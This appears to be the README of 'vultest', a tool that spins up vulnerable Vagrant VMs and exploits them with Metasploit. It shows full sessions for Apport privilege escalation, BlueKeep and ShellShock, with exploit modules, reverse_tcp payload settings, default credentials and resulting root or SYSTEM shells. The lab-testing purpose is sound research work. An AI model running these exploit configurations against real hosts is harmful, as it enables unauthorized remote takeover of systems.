There are two modes to execute: batch and interactive.


## Default Host configuration for vulnerable environments
* username: vagrant
* password: vagrant
* IP address: 192.168.177.177


## Batch execution

### Local attack, CVE-2014-1318 as an example(Attack Method: Metasploit)
```
❯ ./vultest --CVE CVE-2015-1318 --dir /Users/redsloop/SimpleVulenv --destroy yes  
 __  __     __  __      __         ______    ____       ____        ______
/\ \/\ \   /\ \/\ \    /\ \       /\__  _\  /\  _`\    /\  _`\     /\__  _\
\ \ \ \ \  \ \ \ \ \   \ \ \      \/_/\ \/  \ \ \_\_\  \ \,\_\_\   \/_/\ \/
 \ \ \ \ \  \ \ \ \ \   \ \ \  __    \ \ \   \ \  _\_   \/_\__ \      \ \ \
  \ \ \_/ \  \ \ \_\ \   \ \ \_\ \    \ \ \   \ \ \_\ \   /\ \_\ \     \ \ \
   \ `\___/   \ \_____\   \ \____/     \ \_\   \ \____/   \ `\____\     \ \_\
    `\/__/     \/_____/    \/___/       \/_/    \/___/     \/_____/      \/_/



++++++++++++++++++++ Vulenv Part ++++++++++++++++++++
Vulnerability environment list
+--+-------------+
|id|vulenv name  |
+--+-------------+
|1 |CVE-2015-1318|
+--+-------------+
Select an id for testing vulnerability envrionment? CVE-2015-1318
Do you select a vagrant image in local? no
Do you select a vagrant image in Vagrant Cloud? no
[+] Startup

++++++++++++++++++++ Attack Part ++++++++++++++++++++
[*] Prepare for an attack envionment
If you start the attack, puress ENTER key
[*] Exploit attack
[+] auxiliary/scanner/ssh/ssh_login
[+] exploit/linux/local/apport_abrt_chroot_priv_esc
Result: Attack Succeed(See Report)

[*] Brake into target machine
meterpreter > ifconfig

Interface  1
============
Name         : lo
Hardware MAC : 00:00:00:00:00:00
MTU          : 65536
Flags        : UP,LOOPBACK
IPv4 Address : 127.0.0.1
IPv4 Netmask : 255.0.0.0
IPv6 Address : ::1
IPv6 Netmask : ffff:ffff:ffff:ffff:ffff:ffff::


Interface  2
============
Name         : eth0
Hardware MAC : 08:00:27:3e:b7:7c
MTU          : 1500
Flags        : UP,BROADCAST,MULTICAST
IPv4 Address : 10.0.2.15
IPv4 Netmask : 255.255.255.0
IPv6 Address : fe80::a00:27ff:fe3e:b77c
IPv6 Netmask : ffff:ffff:ffff:ffff::


Interface  3
============
Name         : eth1
Hardware MAC : 08:00:27:37:48:12
MTU          : 1500
Flags        : UP,BROADCAST,MULTICAST
IPv4 Address : 192.168.177.177
IPv4 Netmask : 255.255.255.0
IPv6 Address : fe80::a00:27ff:fe37:4812
IPv6 Netmask : ffff:ffff:ffff:ffff::

meterpreter > exit

++++++++++++++++++++ Report Part ++++++++++++++++++++
Vultest Report

  Vulnerable Environment

    Vulnerable Software
    ● OS Name: ubuntu
    ● OS Version: 14.04.1
    ● Kernel Version: 3.13.0-32-generic

    IP Infomation

      Interface: lo
      ● IPv4: 127.0.0.1/8
      ● IPv6: ::1/128

      Interface: eth0
      ● IPv4: 10.0.2.15/24
      ● IPv6: fe80::a00:27ff:fe3e:b77c/64

      Interface: eth1
      ● IPv4: 192.168.177.177/24
      ● IPv6: fe80::a00:27ff:fe37:4812/64

    Port
    ● 68/tcp(bootpc)
    ● 24409/tcp
    ● 56837/tcp
    ● 52777/tcp
    ● 5432/tcp(postgresql)
    ● 55553/tcp
    ● 22/tcp(ssh)
    ● 51619/tcp

    Services
    ● acpid
    ● apparmor
    ● atd
    ● cron
    ● friendly-recovery
    ● postgresql
    ● resolvconf
    ● rsyslog
    ● udev
    ● vboxadd
    ● vboxadd-service

  Attack Method

    Metasploit

      Module Name: auxiliary/scanner/ssh/ssh_login
      ● RHOSTS : 192.168.177.177
      ● USERNAME : vagrant
      ● PASSWORD : vagrant

      Module Name: exploit/linux/local/apport_abrt_chroot_priv_esc
      ● SESSION : 1
      ● PAYLOAD : linux/x64/meterpreter/reverse_tcp
      ● LHOST : 192.168.177.177

  Vulnerability

    CVE Description
    ┃  The crash reporting feature in Apport 2.13 through 2.17.x before 2.17.1 allows local users to gain privileges
    ┃  via a crafted usr/share/apport/apport file in a namespace (container).

    Affect Software Version(CPE)
    ● cpe:2.3:a:apport_project:apport:2.13:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.13.1:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.13.2:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.13.3:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.14:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.14.1:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.14.2:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.14.3:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.14.4:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.14.5:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.14.6:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.14.7:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.15:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.15.1:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.16:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.16.1:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.16.2:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.17:*:*:*:*:*:*:*

++++++++++++++++++++ Destroy Part ++++++++++++++++++++
Please select the environment you want to delete vulenv
[*] Destroy test_dir(/Users/redsloop/SimpleVulenv)
[+] Destroy the environment
```

### Remote attack, CVE-2019-0708 as an example
```
❯ ./vultest --cve CVE-2019-0708 --attack_user root --attack_passwd toor --attack_host 192.168.57.77 --dir /Users/redsloop/SimpleVulenv --destroy yes
 __  __     __  __      __         ______    ____       ____        ______
/\ \/\ \   /\ \/\ \    /\ \       /\__  _\  /\  _`\    /\  _`\     /\__  _\
\ \ \ \ \  \ \ \ \ \   \ \ \      \/_/\ \/  \ \ \_\_\  \ \,\_\_\   \/_/\ \/
 \ \ \ \ \  \ \ \ \ \   \ \ \  __    \ \ \   \ \  _\_   \/_\__ \      \ \ \
  \ \ \_/ \  \ \ \_\ \   \ \ \_\ \    \ \ \   \ \ \_\ \   /\ \_\ \     \ \ \
   \ `\___/   \ \_____\   \ \____/     \ \_\   \ \____/   \ `\____\     \ \_\
    `\/__/     \/_____/    \/___/       \/_/    \/___/     \/_____/      \/_/


Vulnerability environment list
+--+-----------+
|id|vulenv name|
+--+-----------+
|1 |BlueKeep   |
+--+-----------+
Select an id for testing vulnerability envrionment? BlueKeep
[*] Create vulnerability environment
Please, you select a vagrant image below:
  OS name: windows
  OS version: 7
Vagrant box list in your machine
+--+------------------------+-----------+
|id|box name                |box version|
+--+------------------------+-----------+
|1 |bento/centos-6.6        |2.1.0      |
|2 |redsloop/CentOS-6.5     |1.0        |
|3 |redsloop/CentOS-6.8     |1.0        |
|4 |redsloop/CentOS-7.0.1406|1.0        |
|5 |redsloop/CentOS-7.1.1503|1.0        |
|6 |redsloop/CentOS-7.2.1511|1.0        |
|7 |redsloop/CentOS-7.3.1611|1.0        |
|8 |redsloop/CentOS-7.4.1708|1.0        |
|9 |redsloop/CentOS-7.5.1804|1.0        |
|10|redsloop/ubuntu-14.04.0 |3.0        |
|11|redsloop/ubuntu-14.04.1 |3.0        |
|12|redsloop/ubuntu-14.04.2 |3.0        |
|13|redsloop/ubuntu-14.04.3 |3.0        |
|14|redsloop/ubuntu-14.04.4 |3.0        |
|15|redsloop/ubuntu-16.04.1 |3.0        |
|16|redsloop/ubuntu-16.04.2 |3.0        |
|17|redsloop/ubuntu-16.04.3 |3.0        |
|18|redsloop/ubuntu-16.04.4 |3.0        |
|19|redsloop/ubuntu-18.04.0 |2.0        |
|20|redsloop/ubuntu-18.04.1 |2.0        |
|21|windows7-x64            |0          |
+--+------------------------+-----------+
Select an id for testing vagrant image? windows7-x64:0
[+] Start up
If you start the attack, puress ENTER key
[+] Metasploit server
[*] Exploit attack
[+] exploit/windows/rdp/cve_2019_0708_bluekeep_rce
[*] Brake into target machine
whoami
whoami
nt authority\system

C:\Windows\system32>exit
Vultest Report

  Target Host

    Vulnerable Software
    ● Name: windows
    ● Version: 7
    ● Build Version: 10.0.14409.1005

    IP Infomation

      Network Adapter: イーサネット アダプター ローカル エリア接続 2
      ● IPv4: 192.168.177.177
      ● IPv6: fe80::752a:abb8:162:5e29%18

      Network Adapter: イーサネット アダプター ローカル エリア接続
      ● IPv4: 10.0.2.15
      ● IPv6: fe80::4cb3:f3a1:6e08:33f0%11

    Port
    ● 135/TCP
    ● 445/TCP
    ● 554/TCP
    ● 2869/TCP
    ● 3389/TCP
    ● 5357/TCP
    ● 5985/TCP
    ● 5986/TCP
    ● 10243/TCP
    ● 47001/TCP
    ● 49152/TCP
    ● 49153/TCP
    ● 49154/TCP
    ● 49155/TCP
    ● 49158/TCP
    ● 139/TCP
    ● 49172/TCP(2869)
    ● 3702/UDP(49172)
    ● 5004/UDP(3702)
    ● 5005/UDP(5004)
    ● 5355/UDP(5005)
    ● 49398/UDP(5355)
    ● 137/UDP(49398)
    ● 138/UDP(137)
    ● 1900/UDP(138)
    ● 60599/UDP(1900)
    ● 60600/UDP(1900)
    ● 60598/UDP(1900)
    ● 49399/UDP(5355)
    ● 60597/UDP(1900)
    ● 60596/UDP(1900)
    ● 60595/UDP(1900)

    Services
    ● AeLookupSvc
    ● AudioEndpointBu…
    ● AudioSrv
    ● BFE
    ● BITS
    ● Browser
    ● CertPropSvc
    ● clr_optimizatio…
    ● clr_optimizatio…
    ● CryptSvc
    ● CscService
    ● DcomLaunch
    ● Dhcp
    ● Dnscache
    ● DPS
    ● eventlog
    ● EventSystem
    ● FDResPub
    ● FontCache
    ● gpsvc
    ● iphlpsvc
    ● KeyIso
    ● LanmanServer
    ● LanmanWorkstation
    ● lmhosts
    ● MMCSS
    ● MpsSvc
    ● netprofm
    ● NlaSvc
    ● nsi
    ● PcaSvc
    ● PlugPlay
    ● PolicyAgent
    ● Power
    ● ProfSvc
    ● RpcEptMapper
    ● RpcSs
    ● SamSs
    ● Schedule
    ● SENS
    ● SessionEnv
    ● ShellHWDetection
    ● sppsvc
    ● SSDPSRV
    ● SysMain
    ● TermService
    ● Themes
    ● TrkWks
    ● UmRdpService
    ● upnphost
    ● UxSms
    ● VBoxService
    ● WdiServiceHost
    ● WdiSystemHost
    ● WerSvc
    ● WinDefend
    ● WinHttpAutoProx…
    ● Winmgmt
    ● WinRM
    ● WMPNetworkSvc
    ● wscsvc
    ● WSearch
    ● wuauserv

  Attack Method

      Module Name : exploit/windows/rdp/cve_2019_0708_bluekeep_rce
      ● TARGET : 2
      ● RHOSTS : 192.168.177.177
      ● PAYLOAD : windows/x64/shell/reverse_tcp

  Vulnerability

    CVE Description
    ┃  A remote code execution vulnerability exists in Remote Desktop Services formerly known as Terminal Services
    ┃  when an unauthenticated attacker connects to the target system using RDP and sends specially crafted
    ┃  requests, aka
    ┃  ‘Remote Desktop Services Remote Code Execution Vulnerability’.

    Affect Software Version (CPE)
    ● cpe:2.3:o:microsoft:windows_7:-:sp1:*:*:*:*:*:*
    ● cpe:2.3:o:microsoft:windows_server_2003:-:sp2:*:*:*:*:x64:*
    ● cpe:2.3:o:microsoft:windows_server_2003:-:sp2:*:*:*:*:x86:*
    ● cpe:2.3:o:microsoft:windows_server_2003:r2:sp2:*:*:*:*:*:*
    ● cpe:2.3:o:microsoft:windows_server_2008:-:sp2:*:*:*:*:*:*
    ● cpe:2.3:o:microsoft:windows_server_2008:r2:sp1:*:*:*:*:itanium:*
    ● cpe:2.3:o:microsoft:windows_server_2008:r2:sp1:*:*:*:*:x64:*
    ● cpe:2.3:o:microsoft:windows_vista:-:sp2:*:*:*:*:*:*
    ● cpe:2.3:o:microsoft:windows_xp:-:sp2:*:*:professional:*:x64:*
    ● cpe:2.3:o:microsoft:windows_xp:-:sp3:*:*:*:*:x86:*

[+] Destroy vulnerable environment
[+] Destroy test_dir(/Users/redsloop/SimpleVulenv)
[*] Delete the vulnerable environment for CVE-2019-0708
```

***

## Interactive execution

## Launch vultest
```
❯ ./vultest                                                                                                                                                 
 __  __     __  __      __         ______    ____       ____        ______
/\ \/\ \   /\ \/\ \    /\ \       /\__  _\  /\  _`\    /\  _`\     /\__  _\
\ \ \ \ \  \ \ \ \ \   \ \ \      \/_/\ \/  \ \ \_\_\  \ \,\_\_\   \/_/\ \/
 \ \ \ \ \  \ \ \ \ \   \ \ \  __    \ \ \   \ \  _\_   \/_\__ \      \ \ \
  \ \ \_/ \  \ \ \_\ \   \ \ \_\ \    \ \ \   \ \ \_\ \   /\ \_\ \     \ \ \
   \ `\___/   \ \_____\   \ \____/     \ \_\   \ \____/   \ `\____\     \ \_\
    `\/__/     \/_____/    \/___/       \/_/    \/___/     \/_____/      \/_/


vultest >
```

### Remote attack, CVE-2014-6271 as an example
Before the test, you need to start a host to carry out an attack.
Currently, only Metasploit is supported as an attack tool.
We recommend Kali Linux, as a virtual machine if desired.

Let's say IP address of the attack host is 192.168.57.77.

```
❯ ./vultest                                                                                                                                          
 __  __     __  __      __         ______    ____       ____        ______
/\ \/\ \   /\ \/\ \    /\ \       /\__  _\  /\  _`\    /\  _`\     /\__  _\
\ \ \ \ \  \ \ \ \ \   \ \ \      \/_/\ \/  \ \ \_\_\  \ \,\_\_\   \/_/\ \/
 \ \ \ \ \  \ \ \ \ \   \ \ \  __    \ \ \   \ \  _\_   \/_\__ \      \ \ \
  \ \ \_/ \  \ \ \_\ \   \ \ \_\ \    \ \ \   \ \ \_\ \   /\ \_\ \     \ \ \
   \ `\___/   \ \_____\   \ \____/     \ \_\   \ \____/   \ `\____\     \ \_\
    `\/__/     \/_____/    \/___/       \/_/    \/___/     \/_____/      \/_/


vultest > set TESTDIR /Users/redsloop/ShellShock-vulenv
[*] testdir => /Users/redsloop/ShellShock-vulenv
vultest > set ATTACKHOST 192.168.57.77
[*] attackhost => 192.168.57.77
vultest > set ATTACKUSER root
[*] attackuser => root
vultest > set ATTACKPASSWD toor
[*] attackpasswd => toor
vultest > test CVE-2014-6271
Vulnerability environment list
+--+---------------------------------+
|id|vulenv name                      |
+--+---------------------------------+
|1 |ShellShock(meterpreter)          |
|2 |ShellShock(shell)                |
|3 |CVE-2014-6271(yum install httpd) |
|4 |CVE-2014-6271(yum install latest)|
+--+---------------------------------+
Select an id for testing vulnerability envrionment? ShellShock(meterpreter)
[*] Create vulnerability environment
Do you select a vagrant image in local? no
Do you select a vagrant image in Vagrant Cloud? no
[+] Start up
[+] Reload
CVE-2014-6271 > exploit
[+] Metasploit server
[*] Exploit attack
[+] exploit/multi/http/apache_mod_cgi_bash_env_exec
[*] Brake into target machine
meterpreter > ipconfig

Interface  1
============
Name         : lo
Hardware MAC : 00:00:00:00:00:00
MTU          : 16436
Flags        : UP,LOOPBACK
IPv4 Address : 127.0.0.1
IPv4 Netmask : 255.0.0.0
IPv6 Address : ::1
IPv6 Netmask : ffff:ffff:ffff:ffff:ffff:ffff::


Interface  2
============
Name         : eth0
Hardware MAC : 08:00:27:10:fe:e8
MTU          : 1500
Flags        : UP,BROADCAST,MULTICAST
IPv4 Address : 10.0.2.15
IPv4 Netmask : 255.255.255.0
IPv6 Address : fe80::a00:27ff:fe10:fee8
IPv6 Netmask : ffff:ffff:ffff:ffff::


Interface  3
============
Name         : eth1
Hardware MAC : 08:00:27:a1:ea:48
MTU          : 1500
Flags        : UP,BROADCAST,MULTICAST
IPv4 Address : 192.168.177.177
IPv4 Netmask : 255.255.255.0
IPv6 Address : fe80::a00:27ff:fea1:ea48
IPv6 Netmask : ffff:ffff:ffff:ffff::

meterpreter > exit
```

### Local attack, CVE-2015-1318 as an example
```
❯ ./vultest                                                                                                                                                 
 __  __     __  __      __         ______    ____       ____        ______
/\ \/\ \   /\ \/\ \    /\ \       /\__  _\  /\  _`\    /\  _`\     /\__  _\
\ \ \ \ \  \ \ \ \ \   \ \ \      \/_/\ \/  \ \ \_\_\  \ \,\_\_\   \/_/\ \/
 \ \ \ \ \  \ \ \ \ \   \ \ \  __    \ \ \   \ \  _\_   \/_\__ \      \ \ \
  \ \ \_/ \  \ \ \_\ \   \ \ \_\ \    \ \ \   \ \ \_\ \   /\ \_\ \     \ \ \
   \ `\___/   \ \_____\   \ \____/     \ \_\   \ \____/   \ `\____\     \ \_\
    `\/__/     \/_____/    \/___/       \/_/    \/___/     \/_____/      \/_/


vultest > set TESTDIR /Users/redsloop/local-vulenv
[*] testdir => /Users/redsloop/local-vulenv
vultest > test CVE-2015-1318
Vulnerability environment list
+--+-------------+
|id|vulenv name  |
+--+-------------+
|1 |CVE-2015-1318|
+--+-------------+
Select an id for testing vulnerability envrionment? CVE-2015-1318
[*] Create vulnerability environment
Do you select a vagrant image in local? no
Do you select a vagrant image in Vagrant Cloud? no
[+] Start up
CVE-2015-1318 > exploit
[*] Change value of ATTACKHOST
[*] ATTACKHOST => 192.168.177.177
[*] Exploit attack
[+] auxiliary/scanner/ssh/ssh_login
[+] exploit/linux/local/apport_abrt_chroot_priv_esc
[*] Brake into target machine
meterpreter > ipconfig

Interface  1
============
Name         : lo
Hardware MAC : 00:00:00:00:00:00
MTU          : 65536
Flags        : UP,LOOPBACK
IPv4 Address : 127.0.0.1
IPv4 Netmask : 255.0.0.0
IPv6 Address : ::1
IPv6 Netmask : ffff:ffff:ffff:ffff:ffff:ffff::


Interface  2
============
Name         : eth0
Hardware MAC : 08:00:27:3e:b7:7c
MTU          : 1500
Flags        : UP,BROADCAST,MULTICAST
IPv4 Address : 10.0.2.15
IPv4 Netmask : 255.255.255.0
IPv6 Address : fe80::a00:27ff:fe3e:b77c
IPv6 Netmask : ffff:ffff:ffff:ffff::


Interface  3
============
Name         : eth1
Hardware MAC : 08:00:27:d4:c0:71
MTU          : 1500
Flags        : UP,BROADCAST,MULTICAST
IPv4 Address : 192.168.177.177
IPv4 Netmask : 255.255.255.0
IPv6 Address : fe80::a00:27ff:fed4:c071
IPv6 Netmask : ffff:ffff:ffff:ffff::

meterpreter > exit
```

## Report the test
```
CVE-2014-6271 > report
Vultest Report

  Target Host

    Vulnerable Software
    ● bash : 4.3.20

    Operating System
    ● Name: centos
    ● Version: 6.5
    ● Kernel Version: 2.6.32-431.el6.x86_64

    Related Software
    ● gcc : 4.4.7-23.el6
    ● make : 3.81-23.el6
    ● pcre : 7.8-6.el6
    ● wget : 1.12-10.el6
    ● apache-httpd : 2.2.15

    IP Infomation

      Interface: lo
      ● IPv4: 127.0.0.1/8
      ● IPv6: ::1/128

      Interface: eth0
      ● IPv4: 10.0.2.15/24
      ● IPv6: fe80::a00:27ff:fe10:fee8/64

      Interface: eth1
      ● IPv4: 192.168.177.177/24
      ● IPv6: fe80::a00:27ff:fea1:ea48/64

    Port
    ● 68/udp(bootpc)
    ● 80/tcp(http)
    ● 22/tcp(ssh)
    ● 25/tcp(smtp)

    Services
    ● auditd
    ● crond
    ● master
    ● rsyslogd
    ● openssh-daemon

  Attack Method

      Module Name : exploit/multi/http/apache_mod_cgi_bash_env_exec
      ● RHOST : 192.168.177.177
      ● TARGETURI : http://192.168.177.177/cgi-bin/test.cgi
      ● PAYLOAD : linux/x86/meterpreter/reverse_tcp

  Vulnerability

    CVE Description
    ┃  GNU Bash through 4.3 processes trailing strings after function definitions in the values of environment
    ┃  variables, which allows remote attackers to execute arbitrary code via a crafted environment, as demonstrated
    ┃  by vectors involving the ForceCommand feature in OpenSSH sshd, the mod_cgi and mod_cgid modules in the
    ┃  Apache HTTP Server, scripts executed by unspecified DHCP clients, and other situations in which setting
    ┃  the environment occurs across a privilege boundary from Bash execution, aka
    ┃  “ShellShock.” NOTE: the original
    ┃  fix for this issue was incorrect; CVE-2014-7169 has been assigned to cover the vulnerability that is
    ┃  still present after the incorrect fix.

    Affect Software Version (CPE)
    ● cpe:2.3:a:gnu:bash:1.14.0:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:1.14.1:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:1.14.2:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:1.14.3:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:1.14.4:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:1.14.5:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:1.14.6:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:1.14.7:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.0:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.01:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.01.1:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.02:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.02.1:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.03:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.04:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.05:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.05:a:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.05:b:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:3.0:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:3.0.16:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:3.1:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:3.2:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:3.2.48:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:4.0:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:4.0:rc1:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:4.1:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:4.2:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:4.3:*:*:*:*:*:*:*
```